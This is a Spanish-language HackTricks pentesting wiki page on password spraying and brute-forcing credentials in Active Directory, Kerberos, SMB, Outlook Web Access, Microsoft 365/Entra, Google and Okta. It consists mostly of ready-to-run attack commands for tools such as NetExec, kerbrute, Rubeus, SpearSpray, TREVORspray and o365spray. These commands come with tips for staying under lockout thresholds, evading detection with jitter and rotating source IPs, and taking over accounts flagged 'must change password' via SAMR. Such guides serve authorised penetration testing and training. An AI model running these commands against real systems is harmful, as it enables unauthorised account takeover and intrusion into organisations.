# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>Password Spraying / Fuerza bruta

{{#include ../../banners/hacktricks-training.md}}


## **Password Spraying**

Una vez que hayas encontrado varios **nombres de usuario válidos**, puedes probar las **contraseñas más comunes** (ten en cuenta la política de contraseñas del entorno) con cada uno de los usuarios descubiertos.\
Por **defecto**, la **longitud** **mínima** de la **contraseña** es **7**.

Las listas de nombres de usuario comunes también podrían ser útiles: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

Ten en cuenta que **podrías bloquear algunas cuentas si pruebas varias contraseñas incorrectas** (por defecto, más de 10).

### <span class="translation-source-anchor" id="get-password-policy"></span>Obtener la política de contraseñas

Si tienes las credenciales de algún usuario o una shell como usuario del dominio, puedes **obtener la política de contraseñas con**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="explotación-desde-linux-o-todos"></span><span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Explotación desde Linux (o desde cualquier sistema)

- Uso de **crackmapexec:**

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- Uso de **NetExec (sucesor de CME)** para realizar password spraying dirigido y de bajo ruido a través de SMB/WinRM:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- Usando [**kerbrute**](https://github.com/ropnop/kerbrute) (Go)

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**(puedes indicar el número de intentos para evitar bloqueos):**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- Usando [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute) (python) - NO SE RECOMIENDA: A VECES NO FUNCIONA<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- Con el módulo `scanner/smb/smb_login` de **Metasploit**:

![Password Spraying - Fuerza bruta: con el módulo scanner/smb/smb login de Metasploit](<../../images/image (745).png>)

- Usando **rpcclient**:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Desde Windows

- Con la versión de [Rubeus](https://github.com/Zer1t0/Rubeus) que incluye el módulo brute:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- Con [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) (puede obtener los usuarios del dominio de forma predeterminada, consultar la política de contraseñas del dominio y limitar los intentos según esta):<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- Con [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>Identificar y tomar el control de cuentas con «Password must change at next logon» (SAMR)

Una técnica poco ruidosa consiste en probar una contraseña inocua o vacía en varias cuentas y detectar las que devuelven STATUS_PASSWORD_MUST_CHANGE. Esto indica que se forzó el vencimiento de la contraseña y que puede cambiarse sin conocer la anterior.<sup>[[9]](#references)[[10]](#references)</sup>

Procedimiento:
- Enumerar los usuarios (mediante fuerza bruta de RID a través de SAMR) para crear la lista de objetivos:

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- Prueba una contraseña vacía en múltiples cuentas y continúa con las que den resultado para identificar las cuentas que deben cambiarla en el próximo inicio de sesión:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- Para cada cuenta encontrada, cambia la contraseña mediante SAMR con el módulo de NetExec (no se necesita la contraseña anterior cuando está activada la opción "must change"):

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

Notas operativas:
- Asegúrate de que el reloj de tu equipo esté sincronizado con el DC antes de realizar operaciones basadas en Kerberos: `sudo ntpdate <dc_fqdn>`.
- Un [+] sin (Pwn3d!) en algunos módulos (p. ej., RDP/WinRM) significa que las credenciales son válidas, pero la cuenta no tiene permisos de inicio de sesión interactivo.

## <span class="translation-source-anchor" id="brute-force"></span>Fuerza bruta

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="spraying-de-pre-autenticación-de-kerberos-con-targeting-mediante-ldap-y-throttling-consciente-de-pso-spearspray"></span><span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>Password spraying mediante preautenticación Kerberos con selección de objetivos por LDAP y limitación de intentos según las PSO (SpearSpray)

El password spraying basado en la preautenticación Kerberos genera menos ruido que los intentos de autenticación mediante SMB/NTLM/LDAP y se ajusta mejor a las políticas de bloqueo de AD. SpearSpray combina la selección de objetivos mediante LDAP, un motor de patrones y el conocimiento de las políticas (política de dominio + PSO + margen de badPwdCount) para realizar intentos de forma precisa y segura. También puede marcar las cuentas comprometidas en Neo4j para el análisis de rutas de BloodHound.<sup>[[1]](#references)</sup>

Ideas clave:
- Descubrimiento de usuarios mediante LDAP con paginación y compatibilidad con LDAPS, opcionalmente mediante filtros LDAP personalizados.
- Filtrado según la política de bloqueo del dominio y las PSO para dejar un margen configurable de intentos (umbral) y evitar el bloqueo de usuarios.
- Validación de la preautenticación Kerberos mediante enlaces rápidos de gssapi (genera eventos 4768/4771 en los DC en lugar de 4625).
- Generación de contraseñas basada en patrones y específica para cada usuario, mediante variables como nombres y valores temporales derivados del pwdLastSet de cada usuario.
- Control del ritmo de ejecución mediante hilos, variación aleatoria de los intervalos y un número máximo de solicitudes por segundo.
- Integración opcional con Neo4j para marcar los usuarios bajo control del atacante en BloodHound.

Uso básico y descubrimiento:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

Selección de objetivos y control de patrones:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

Controles de sigilo y seguridad:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Enriquecimiento de Neo4j/BloodHound:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

Descripción general del sistema de patrones (patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

Las variables disponibles incluyen:
- {name}, {samaccountname}
- Variables temporales basadas en el pwdLastSet de cada usuario (o en whenCreated): {year}, {short_year}, {month_number}, {month_en}, {season_en}
- Elementos auxiliares de composición y token de la organización: {separator}, {suffix}, {extra}

Notas operativas:
- Es preferible consultar el emulador de PDC con -dc para obtener el badPwdCount y la información relacionada con las políticas más fiables.
- El restablecimiento de badPwdCount se produce en el siguiente intento tras la ventana de observación; ten en cuenta el umbral y los tiempos para evitar bloqueos.
- Los intentos de preautenticación Kerberos aparecen como eventos 4768/4771 en la telemetría de los DC; usa jitter y limitación de la tasa de intentos para pasar desapercibido.

> Consejo: El tamaño de página LDAP predeterminado de SpearSpray es 200; ajústalo con -lps según sea necesario.

## Outlook Web Access

Hay varias herramientas para el p**assword spraying en Outlook**.

- Con [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/)
- con [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/)
- Con [Ruler](https://github.com/sensepost/ruler) (¡fiable!)<sup>[[5]](#references)</sup>
- Con [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) (Powershell)
- Con [MailSniper](https://github.com/dafthack/MailSniper) (Powershell)

Para usar cualquiera de estas herramientas, necesitas una lista de usuarios y una contraseña o una lista pequeña de contraseñas con las que realizar el spraying.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## Microsoft 365 / Entra ID

Para realizar password spraying en la nube, primero identifica si el tenant es **administrado**, **federado** o **híbrido**, porque el endpoint y el comportamiento de bloqueo pueden diferir de los de AD local. En Microsoft Entra, **Smart Lockout** cambia la forma en que los intentos repetidos consumen el margen de intentos antes del bloqueo:<sup>[[7]](#references)</sup>

- Repetir la **misma contraseña incorrecta** no sigue incrementando el contador de bloqueo, pero probar **nuevas contraseñas candidatas** sí lo hace.
- Las ubicaciones **conocidas** y **desconocidas** tienen contadores **separados**.
- Los tenants que usan **autenticación de paso (PTA)** no se benefician del seguimiento de hashes de contraseñas incorrectas, así que trátalos más como objetivos clásicos en los que hay que tener cuidado con los bloqueos.

En la práctica, prueba **una contraseña por ronda**, deja suficiente tiempo entre rondas y da preferencia a herramientas que puedan detectar el flujo de autenticación real del tenant antes de enviar intentos.

- Con [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray), puedes recopilar información sobre el tenant, descubrir el `token_endpoint`, realizar password spraying contra `msol`/`adfs`/`owa`/`okta` y distribuir el tráfico entre varias direcciones IP de salida:

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- Con [**Spray365**](https://github.com/MarkoH17/Spray365), puedes preparar de antemano un **plan de ejecución** reanudable, aleatorizar el orden de autenticación y aplicar un **retraso mínimo por usuario** para mantenerte fuera del período de bloqueo:

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- Con [**o365spray**](https://github.com/0xZDH/o365spray), puedes validar el tenant, enumerar usuarios con módulos como `onedrive` y realizar password spraying mediante `oauth2` o `adfs`, manteniendo **un intento por usuario** en cada ventana de bloqueo. Si ya tienes una API de FireProx, pásala con `--proxy-url` para distribuir las IP de origen:

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

Las técnicas operativas recientes también han evolucionado hacia el **password spraying distribuido desde la nube**. [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration) admite ventanas temporales, mezcla de contraseñas, password spraying contra ADFS/M365 y exfiltración automática tras la autenticación. En casos reales recientes también se han utilizado la enumeración de cuentas mediante la **API de Microsoft Teams** y la **rotación de regiones de AWS** para distribuir las oleadas de password spraying entre múltiples ubicaciones geográficas de origen.<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [SpearSpray – Mejora tu password spraying en Active Directory con información sobre los usuarios](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Ataques de fuerza bruta contra Kerberos con Impacket (Python)](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – Una herramienta de password spraying para credenciales de Active Directory](https://github.com/Greenwolf/Spray)
- [4] [Password spraying en Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Password spraying contra Outlook Web Access: shell remota](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [Password spraying y otras posibilidades con RPCCLIENT](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Bloqueo inteligente de Microsoft Entra](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint: Los atacantes despliegan TeamFiltration: campaña de apropiación de cuentas](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf: del password spraying a gMSA y a DA/SYSTEM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — LDAP anónimo → Password spraying → SeBackupPrivilege → Administrador de dominio](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
